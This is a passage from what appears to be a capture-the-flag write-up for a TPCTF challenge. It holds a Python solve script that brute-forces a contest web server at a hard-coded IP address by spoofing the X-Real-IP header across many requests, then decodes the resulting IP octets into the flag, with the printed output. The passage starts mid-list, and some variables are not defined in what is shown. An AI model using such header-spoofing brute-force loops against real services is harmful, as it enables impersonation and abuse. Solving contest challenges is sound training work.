'Hat', 'Dab', 'Nai', 'Jez', 'Was', 'Bon', 'Kid', 'Him', 'Tia', 'Bin', 'Wep', 'Dup', 'Yue', 'Maa', 'Hao', 'Suv', 'Ken', 'Mod', 'Kan', 'Moc', 'Cow', 'Sex', 'Ben', 'Deg', 'Gaf', 'Yaw', 'Luk', 'Faa', 'Bow', 'Ror', 'Bee', 'Cob', 'Loy', 'Row', 'Det', 'Nut', 'Rah', 'Coi', 'Rap', 'Def', 'Hie', 'Tic', 'Wis', 'Mew', 'Dav', 'Sir', 'Zoe', 'Zin', 'Uac', 'Rab', 'Yen', 'Sip', 'Nip', 'Bir', 'Pak', 'Kar', 'Gen', 'Kea', 'Sor', 'Lod', 'Fas', 'Sif', 'Zag', 'Rea', 'Wed', 'Vex', 'Lem', 'Sob', 'Sue', 'Lar', 'Rav', 'Sou', 'Bev', 'Kek', 'Kol', 'Rae', 'Map', 'Dah', 'Pee', 'Tam', 'Loc', 'Boc', 'Coz', 'Ful', 'Paz', 'Hop', 'Bui', 'Ref', 'Coo', 'Rez', 'Seq', 'Lou', 'Hon', 'Leo', 'Bis', 'Dia', 'Hui', 'Mai', 'Pez', 'Boy', 'Rog', 'Dac', 'Tut', 'Rut', 'Cuz', 'Now', 'Nii', 'Yas', 'Doj', 'Saw', 'Bex', 'Fom']
todo=['VicCouNeaGas', 'DemHohBojWod', 'PowFitGuoRut', 'VetTasBesDae', 'FasLiuTasJoi', 'DevRecWoeDia', 'BogHubSorHad', 'BagLibYupSix', 'MowPetBecZan', 'LonRecRipLuk', 'KarYapTajGot',
 'TiaLiuFayDic', 'VizDivCitBot', 'LeaLatReaSac', 'FasLiuVicToc', 'KunSadMerMun', 'LemLiuGuoReq']
def int_to_ip(ip_int):
    return socket.inet_ntoa(struct.pack("!I", ip_int))
def split_string(s):
    return [s[i:i+3] for i in range(0, len(s), 3)]
flag=''
for j in todo:
    p=split_string(j)
    for i in p:
        if i in a:
            aa=a.index(i)
        if i in b:
            bb=b.index(i)
        if i in c:
            cc=c.index(i)
    for i in range(255):
        t=s.get('http://1.95.184.40:8520',headers={'X-Real-IP':int_to_ip(bb+103*aa+103*513*cc+103*513*313*i)})
        m=t.text
        w=m.find('Post a Message')
        # print(m[w+60:w+60+12])
        if m[w+60:w+60+12]==j:
            print(int_to_ip(bb+103*aa+103*513*cc+103*513*313*i))
            for k in int_to_ip(bb+103*aa+103*513*cc+103*513*313*i).split('.'):
                flag+=chr(int(k))
print(flag)
```

```python
84.80.67.84
70.123.102.105
110.97.108.108
121.95.116.104
101.95.99.114
105.109.105.110
97.108.53.95
119.104.48.95
112.117.98.108
105.53.104.101
100.95.116.104
101.53.101.95
53.112.97.109
95.119.101.114
101.95.97.114
114.101.53.116
101.100.125.32
TPCTF{finally_the_criminal5_wh0_publi5hed_the5e_5pam_were_arre5ted}
```
